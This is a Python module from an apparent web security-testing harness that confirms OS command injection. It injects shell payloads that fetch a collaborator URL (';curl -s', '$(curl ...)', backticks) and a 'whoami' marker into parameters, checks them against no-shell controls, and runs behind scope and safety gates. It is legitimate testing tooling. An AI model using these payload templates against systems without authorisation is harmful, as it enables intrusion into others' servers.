"""
OS command-injection confirmation leg (deterministic, OOB via the in-process
collaborator).

The command_injection agent can only GUESS that a parameter reaches a shell. This
proves it out-of-band the same way the SSRF/XXE legs do: inject a shell payload
whose only effect is to fetch a unique collaborator URL, send the request, and
watch for the target to CALL BACK. A callback that comes for the payload every time and never
for the same address without shell syntax (call_proof.py) is proof the injected command ran
-- confirmed command injection -- with zero reliance on the response body (blind
injection included) and without running any payload that reads, writes, or
destroys anything on the target (the fetch is the whole payload).

Fires on command_injection findings; injects into every query/body parameter.
Scope-gated; active (validators.active_enabled), and mutating replays of a non-GET
capture additionally need validators.allow_mutating_replay (safety gate).
"""
from __future__ import annotations

import secrets
import time
from dataclasses import dataclass, field
from functools import partial
from typing import Any
from urllib.parse import urlsplit

import httpx

import harness.collaborator as _collab
from harness import global_throttle, guardrails
from harness.control_outcome import CONTROL_FAILED, INCONCLUSIVE
from harness.models import Finding, HttpExchange
from harness.safety_gate import GatedAsyncClient, SafetyGateBlocked
from .routing import LabelRule
from .call_proof import ANY_ADDRESS, PROVEN, UNSENT, CallProof, closing_calls, repeats_for, wait_for_any as _wait_for_any
from .base import SentAnswer, Validator, ValidationResult, artifact_id_of
from . import effects as fx
from .injection_targets import (current_value, param_targets, mutate, replay_headers, select_targets,
                                coverage_note, tested_inputs)
from .timing_case import COMMAND, OFF, Point, TimingProof, TimingSettings

# Shell metacharacters that break out of the surrounding command, tried in order.
# `{u}` is the collaborator URL. Covers POSIX (`;`, `|`, `$()`, backticks,
# newline) and Windows cmd (`&`), and both curl and wget as the fetch tool so the
# leg does not depend on which is installed. Each is a self-contained fetch: the
# callback alone is the signal, so no output needs to come back in-band.
_TEMPLATES = (
    ";curl -s {u}",
    ";wget -qO- {u}",
    "|curl -s {u}",
    "$(curl -s {u})",
    "`curl -s {u}`",
    "&curl -s {u}",
    "\ncurl -s {u}\n",
)
# The same address in the same place with nothing a shell runs or splits at: each sign that
# starts or ends a command is a comma or a blank. A page that fetches addresses out of a text
# takes it as readily, so an address called here too is no injection (call_proof.py).
_OOB_CONTROL = {tmpl: control for tmpl, control in zip(_TEMPLATES, (
    ",curl -s {u}", ",wget -qO- {u}", ",curl -s {u}", ",,curl -s {u} ", ",curl -s {u} ", ",curl -s {u}",
    " curl -s {u} "), strict=True)}
# The very signs of each payload around the address and no program: a shell takes the address for
# the name of a command, finds none and calls nothing; a page sees the same surroundings.
_OOB_SIGNS = {tmpl: signs for tmpl, signs in zip(_TEMPLATES, (
    ";{u}", ";{u}", "|{u}", "$({u})", "`{u}`", "&{u}", "\n{u}\n"), strict=True)}
# Bound the fan-out: params x templates sends per finding.
_MAX_PARAMS = 6
# G2b: what holds the out-of-band half when validators.oob_callbacks_enabled is false.
_OOB_OFF = guardrails.make("callbacks_disabled",
                           reason="callback probes are disabled by policy",
                           consequence="opens a callback listener and sends probes that make "
                                       "the target call it (blind detection)")
# The expected marker is assembled by the shell from two separated pieces, so
# a plain reflector never contains it. POSIX `printf` joins an argument through
# `%s`; Windows cmd removes the caret escape before echoing.
_INBAND = (";whoami;printf {a}%s {b}", "|whoami;printf {a}%s {b}",
           "& whoami & echo {a}^{b}")
# The same two pieces with the joining syntax but no command separator. A
# target that answers this with the joined marker transforms text (a sanitiser
# stripping `^`, a formatter expanding `%s`) instead of running a shell, so an
# in-band marker only confirms when its control comes back without it.
_INBAND_CONTROL = {_INBAND[0]: "{a}%s {b}", _INBAND[1]: "{a}%s {b}", _INBAND[2]: "{a}^{b}"}


def judge_sleep_timing(baseline_ms: int, short_ms: int, long_ms: int,
                       short_seconds: int, long_seconds: int) -> str:
    """One differential sleep probe (the Burp plane's timing check, ported from
    CommandInjectionTimingLogic), pure. The same injected sleep asked for
    `short_seconds` and `long_seconds`: "timing" when both responses are slower
    than the baseline by at least 40% of their requested sleep AND the long-minus-
    short delta is 0.5x-2.5x the requested difference (ordinary jitter does not
    scale with a number in the payload); "slow" when only both are slower;
    else "rejected". Timing is weaker evidence than a callback or an in-band
    marker, so the plane records it as evidence, never as a confirmation."""
    expected_delta = (long_seconds - short_seconds) * 1000
    both_slower = (short_ms > baseline_ms + short_seconds * 1000 * 0.4
                   and long_ms > baseline_ms + long_seconds * 1000 * 0.4)
    tracks = expected_delta * 0.5 <= long_ms - short_ms <= expected_delta * 2.5
    if both_slower and tracks:
        return "timing"
    return "slow" if both_slower else "rejected"


@dataclass
class _CmdiRun:
    """One validation's shared request parts, and the sends it has made so far."""
    finding: Finding
    exchange: HttpExchange
    targets: list[tuple[str, str]]
    coverage: str
    method: str
    session_ref: Any
    request_headers: dict
    # Every send that got no response, as ("blocked" | "error", description):
    # a check that never reached the target is not a negative.
    unsent: list[tuple[str, str]] = field(default_factory=list)
    sends: int = 0
    held: list[dict] = field(default_factory=list)   # the guardrail of each refused send, first one reported


class CommandInjectionValidator(Validator):
    name = "command_injection"
    polling_excluded = True
    # Engagement-path labels this leg confirms (validators/routing.py).
    engagement_labels = LabelRule(phrases=("command",), exact=frozenset({
        "rce", "remote code execution", "code injection", "shell injection"}),
        # mail_command's class: a mail server reads that command, no shell
        excludes=("mail_command", "mail command"))
    finding_classes = {"command_injection", "command injection", "os command injection",
                       "rce", "remote code execution", "code injection", "shell injection"}
    active = True
    effects = frozenset({fx.READS, fx.WRITES, fx.USES_CREDENTIALS, fx.OUT_OF_BAND})

    def __init__(self, *, allowed_hosts: list[str] | None = None, timeout: float = 10.0,
                 collaborator=None, run_context=None, oob_callbacks_enabled: bool = True,
                 timing: TimingSettings = OFF):
        self.allowed_hosts = allowed_hosts or []
        self.timeout = timeout
        self._collab = collaborator
        self.oob_callbacks_enabled = bool(oob_callbacks_enabled)
        self.run_context = run_context
        self.timing = timing

    def collab(self):
        return _collab.resolve(self._collab)

    def applies(self, finding: Finding, exchange: HttpExchange) -> bool:
        return super().applies(finding, exchange) and bool(param_targets(exchange))

    def _skip(self, why: str, guardrail=None) -> ValidationResult:
        return ValidationResult(self.name, "skipped", "command_injection", summary=why,
                                guardrail=guardrail.to_dict() if guardrail else None)

    async def validate(self, finding: Finding, exchange: HttpExchange) -> ValidationResult:
        from harness.scope_lock import host_in_scope
        if self.allowed_hosts and not host_in_scope(exchange.url, self.allowed_hosts, active_mode=True):
            return self._skip("target origin is out of scope",
                              guardrails.make("scope", reason="target origin is out of scope"))
        targets, coverage = select_targets(finding, param_targets(exchange), _MAX_PARAMS, exchange=exchange)
        if not targets:
            return self._skip("no parameter to inject a shell payload into")
        collab = self.collab() if self.oob_callbacks_enabled else None
        method = (exchange.method or "GET").upper()
        headers = replay_headers(exchange)
        from .transport import bind_session
        session_ref, request_headers = bind_session(self.run_context, headers)
        run = _CmdiRun(finding, exchange, targets, coverage, method, session_ref, request_headers)
        inband = await self._cmdi_step_inband(run)
        if inband is not None:
            return inband
        result = await self._cmdi_step_out_of_band(run, collab)
        if not self.timing.enabled or result.status not in ("not_confirmed", "inconclusive"):
            return result
        return await self._cmdi_step_delay(run, result)

    async def _cmdi_step_delay(self, run: _CmdiRun, result: ValidationResult) -> ValidationResult:
        """Nothing printed a marker and nothing called back: ask the shell to wait
        (validators.timing_proof)."""
        points = [Point(f"{loc} parameter {param!r}", current_value(run.exchange, loc, param),
                        partial(mutate, run.exchange, loc, param), tested_inputs(run.finding, run.targets))
                  for loc, param in run.targets]
        proof = TimingProof(COMMAND, self.name, "command_injection", self.timing, self.run_context,
                            run.finding, run.exchange)
        return await proof.extend(result, points, {"code_execution": True})

    async def _cmdi_send(self, run: _CmdiRun, url: str, body: str, label: str) -> tuple[str, str]:
        """("ok", text) when answered. Otherwise the send is recorded in
        `unsent` and the state is "refused" (scope, gate or budget), "error"
        (an in-run transport failure: the request may have been delivered,
        so the out-of-band wait still runs) or "failed" (a standalone one)."""
        run.sends += 1
        # Only through the run (Validator's no-run guard).
        from harness.run_context import TypedRequest
        outcome = await self.run_context.executor().execute(
            TypedRequest(run.method, url, headers=run.request_headers, body=body or None),
            capability=self.name, session_ref=run.session_ref,
            case_ref=run.finding.finding_id or "", max_redirects=0)
        if not outcome.executed:
            run.unsent.append(("blocked", f"{label}: refused ({outcome.outcome}"
                               + (f": {outcome.error})" if outcome.error else ")")))
            run.held.extend(filter(None, [guardrails.from_outcome(outcome)]))
            return "refused", ""
        if outcome.outcome == "error":
            failure = (getattr(outcome.artifact, "transport_outcome", "")
                       .partition(":")[2] or outcome.error or "transport error")
            run.unsent.append(("error", f"{label}: {failure}"))
            return "error", ""
        return SentAnswer(("ok", outcome.body or ""), outcome.artifact_id)

    async def _cmdi_proof(self, run: _CmdiRun, loc: str, param: str, attack, marker_a: str,
                          marker_b: str, control=None) -> dict:
        """Ticket 6 proof exchanges. Control: the same parameter given the
        marker pieces without shell syntax, named only when its answer lacks
        the joined marker; an in-band confirmation passes the control its
        verdict already used. Baseline: the original request replayed,
        sent last so the target is left as captured. Outside a run neither is
        sent: it would name nothing."""
        if self.run_context is None:
            return {"attack": attack}
        exchange = run.exchange
        if control is None:
            url, body = mutate(exchange, loc, param, f"{marker_a}%s {marker_b}")
            control = await self._cmdi_send(run, url, body, "proof control")
            if control[0] != "ok" or marker_a + marker_b in control[1]:
                control = None
        baseline = await self._cmdi_send(run, exchange.url, exchange.request_body or "", "proof baseline")
        return {"baseline": baseline, "attack": attack, "controls": [control]}

    def _cmdi_incomplete(self, run: _CmdiRun) -> ValidationResult:
        """Blocked or inconclusive: some sends got no response, so no negative."""
        unsent, sends = run.unsent, run.sends
        answered = sends - len(unsent)
        refused = any(kind == "blocked" for kind, _ in unsent)
        failed = "; ".join(w for _, w in unsent[:4])
        return ValidationResult(
            self.name, "blocked" if refused and not answered else "inconclusive",
            "command_injection", confidence=0.0,
            summary=f"Command-injection check incomplete: {len(unsent)} of {sends} send(s) got "
                    f"no response ({failed}); not a negative result",
            evidence=f"Tried {len(run.targets)} parameter(s); {answered} answered send(s) showed no "
                     f"command-output marker and no callback, but a send that never reached "
                     f"the target cannot show one.", guardrail=run.held[0] if run.held else None)

    async def _cmdi_step_inband(self, run: _CmdiRun) -> ValidationResult | None:
        """Prefer an in-band unique marker. Including `whoami` keeps the probe
        read-only while exercising a real command and works on the canonical
        stock-check command-injection shape. The nonce prevents ordinary
        reflection or pre-existing page content from confirming the class."""
        for loc, param in run.targets:
            token = secrets.token_hex(6)
            marker_a, marker_b = f"HV{token[:6]}", token[6:]
            for tmpl in _INBAND:
                decided = await self._cmdi_inband_form(run, loc, param, tmpl, marker_a, marker_b)
                if decided is not None:
                    return decided
        return None

    async def _cmdi_inband_form(self, run: _CmdiRun, loc: str, param: str, tmpl: str,
                                marker_a: str, marker_b: str) -> ValidationResult | None:
        """One in-band shell form and, when its marker comes back, its no-shell control."""
        exchange, marker = run.exchange, marker_a + marker_b
        payload = tmpl.format(a=marker_a, b=marker_b)
        url, body = mutate(exchange, loc, param, payload)
        sent = await self._cmdi_send(run, url, body, f"in-band probe via {loc} {param!r}")
        state, text = sent
        if state == "refused":
            return self._cmdi_incomplete(run)  # the run or the gate refuses the remaining sends too
        if marker not in text:
            return None
        url, body = mutate(exchange, loc, param,
                           _INBAND_CONTROL[tmpl].format(a=marker_a, b=marker_b))
        control = await self._cmdi_send(run, url, body, f"in-band control via {loc} {param!r}")
        if control[0] == "refused":
            return self._cmdi_incomplete(run)
        if control[0] != "ok" or marker in control[1]:
            return None  # no differential: the text joined without a shell
        proof = await self._cmdi_proof(run, loc, param, sent, marker_a, marker_b, control)
        return ValidationResult(
            self.name, "confirmed", "command_injection", confidence=0.95,
            summary=f"OS command injection confirmed: the {loc} parameter {param!r} "
                    "executed a shell command.",
            evidence=f"Injected `{tmpl.format(a='<nonce-a>', b='<nonce-b>')}` "
                     f"into {param!r}; "
                     "the response contained the unique command-output marker.",
            tested_parameters=tested_inputs(run.finding, run.targets),
            impact_facts={"code_execution": True},
        ).with_artifacts(**proof)

    async def _cmdi_step_out_of_band(self, run: _CmdiRun, collab) -> ValidationResult:
        """Blind payloads that fetch a collaborator URL, then one wait for any callback."""
        unusable = self._cmdi_collaborator_unusable(run, collab)
        if unusable is not None:
            return unusable
        probes = await self._cmdi_send_out_of_band(run, collab)
        finding, targets = run.finding, run.targets
        waiting = list(probes)
        hit = await _wait_for_any(collab, waiting, self.timeout) if waiting else None
        doubtful: ValidationResult | None = None
        while hit is not None:
            loc, param, tmpl, sent = probes[hit]
            closing = await self._cmdi_close(run, collab, loc, param, tmpl)
            if closing.verdict == PROVEN:
                return await self._cmdi_called(run, loc, param, tmpl, sent, closing)
            if doubtful is None or closing.verdict == ANY_ADDRESS:
                doubtful = self._cmdi_doubtful(run, loc, param, closing)
            if closing.verdict == UNSENT:
                break
            # One case an input: the calls of its other payloads say the same.
            waiting = [t for t in waiting if probes[t][:2] != (loc, param)]
            hit = await _wait_for_any(collab, waiting, 0.05) if waiting else None
        if doubtful is not None:
            return doubtful
        if run.unsent:
            return self._cmdi_incomplete(run)
        unavailable = _collab.unavailable_result(collab, run.exchange.url, self.name, "command_injection")
        if unavailable is not None:
            return unavailable
        return ValidationResult(
            self.name, "not_confirmed", "command_injection", confidence=0.0,
            summary="No out-of-band callback observed -- parameters do not appear to reach a shell",
            evidence=f"Tried {len(targets)} parameter(s) x {len(_TEMPLATES)} shell payloads; "
                     f"no collaborator hit within the window. Waited once for {len(probes)} "
                     f"callback(s) (timeout {self.timeout:g} s)." + coverage_note(run.coverage, finding, run.exchange),
            control_outcome=run.coverage, tested_parameters=tested_inputs(finding, targets))

    async def _cmdi_close(self, run: _CmdiRun, collab, loc: str, param: str, tmpl: str) -> CallProof:
        """The payload that called against the same address without shell syntax (call_proof.py)."""
        async def send(value: str):
            url, body = mutate(run.exchange, loc, param, value)
            sent = await self._cmdi_send(run, url, body, f"closing repeat via {loc} {param!r}")
            return None if sent[0] == "refused" else sent
        return await closing_calls(collab, send, lambda u: tmpl.format(u=u), lambda u: _OOB_CONTROL[tmpl].format(u=u),
                                   lambda u: _OOB_SIGNS[tmpl].format(u=u), timeout=self.timeout, repeats=repeats_for(run.method))

    async def _cmdi_called(self, run: _CmdiRun, loc: str, param: str, tmpl: str, sent,
                           closing: CallProof) -> ValidationResult:
        """Every address of the payload was called and none of its controls: confirmed."""
        proof = await self._cmdi_proof(run, loc, param, sent, "", "", closing.controls[0])
        return ValidationResult(
            self.name, "confirmed", "command_injection", confidence=0.95,
            summary=f"OS command injection confirmed: a shell payload placed in the {loc} "
                    f"parameter {param!r} executed on the server.",
            evidence=f"Injected a metacharacter-prefixed fetch (`{tmpl.format(u='<collaborator>')}`) "
                     f"into {param!r}; the target ran it and called back out-of-band (blind-safe). "
                     f"{len(closing.attacks)} repeats, each with an address of its own, all called back; no address "
                     f"without shell syntax (`{_OOB_CONTROL[tmpl].format(u='<collaborator>').strip()}`) or with it and without "
                     f"a program (`{_OOB_SIGNS[tmpl].format(u='<collaborator>').strip()}`), sent as often in a random order, "
                     f"did.",
            tested_parameters=tested_inputs(run.finding, run.targets),
            impact_facts={"code_execution": True},
        ).with_artifacts(**proof)

    def _cmdi_doubtful(self, run: _CmdiRun, loc: str, param: str, closing: CallProof) -> ValidationResult:
        """An address was called, but not because a shell ran the payload, or that is not shown."""
        fetches = closing.verdict == ANY_ADDRESS
        return ValidationResult(
            self.name, "inconclusive" if closing.verdict == UNSENT else "not_confirmed", "command_injection",
            confidence=0.0, control_outcome=CONTROL_FAILED if fetches else INCONCLUSIVE,
            summary=f"LEAD, not command injection: the address of a payload in the {loc} parameter {param!r} was called, "
                    f"but {closing.why}." + (" Check the parameter for server-side request forgery (ssrf)."
                                             if fetches else ""),
            evidence="Each repeat had an address of its own, so a late call counts for its own request.",
            limitation=closing.why, tested_parameters=tested_inputs(run.finding, run.targets),
            guardrail=run.held[0] if run.held else None)

    def _cmdi_collaborator_unusable(self, run: _CmdiRun, collab) -> ValidationResult | None:
        """The result when no callback could be recorded (disabled, unreachable, stopped); else None."""
        # A loopback collaborator cannot be reached by a remote target. Avoid
        # multiplying the configured timeout across payloads when it cannot
        # produce evidence; explicit/external collaborators still cover blind
        # command injection.
        if collab is None:
            return ValidationResult(self.name, "inconclusive", "command_injection",
                                    summary="In-band check did not confirm; callback probes disabled by policy",
                                    guardrail=None if self.oob_callbacks_enabled else _OOB_OFF.to_dict())
        exchange = run.exchange
        collab_host = urlsplit(collab.url("reachability-check")).hostname or ""
        target_host = urlsplit(exchange.url).hostname or ""
        if collab_host in {"127.0.0.1", "localhost", "::1"} and target_host not in {
                "127.0.0.1", "localhost", "::1"}:
            if run.unsent:
                return self._cmdi_incomplete(run)
            return ValidationResult(
                self.name, "inconclusive", "command_injection", confidence=0.0,
                summary="Command-injection check incomplete: no in-band marker and the callback "
                        "listener is unreachable; not a negative result",
                evidence=f"Tried {len(run.targets)} parameter(s) across {len(_INBAND)} "
                         "in-band shell forms; loopback collaborator was not reachable from the target.")
        # A stopped listener can record nothing: sending would only spend requests.
        # (Unverified reachability is different -- an exact callback still proves the
        # probe -- so that case sends, and only an absent callback stays inconclusive.)
        if _collab.listener_stopped(collab):
            unavailable = _collab.unavailable_result(collab, exchange.url, self.name, "command_injection")
            if unavailable is not None:
                return self._cmdi_incomplete(run) if run.unsent else unavailable
        return None

    async def _cmdi_send_out_of_band(self, run: _CmdiRun,
                                     collab) -> dict[str, tuple[str, str, str, object]]:
        """Send every out-of-band payload first, each with its own token, so the
        caller waits ONCE for any callback instead of one timed wait per payload."""
        probes: dict[str, tuple[str, str, str, object]] = {}
        for loc, param in run.targets:
            for tmpl in _TEMPLATES:
                token = collab.token()
                payload = tmpl.format(u=collab.url(token))
                url, body = mutate(run.exchange, loc, param, payload)
                sent = await self._cmdi_send(run, url, body, f"out-of-band probe via {loc} {param!r}")
                state, _ = sent
                if state == "refused":
                    # No point trying more templates, but the payloads already
                    # delivered can still call back: wait for them below (the
                    # refusal is in `unsent`, so no hit still ends incomplete).
                    return probes
                if state == "failed":
                    continue
                probes[token] = (loc, param, tmpl, sent)
        return probes
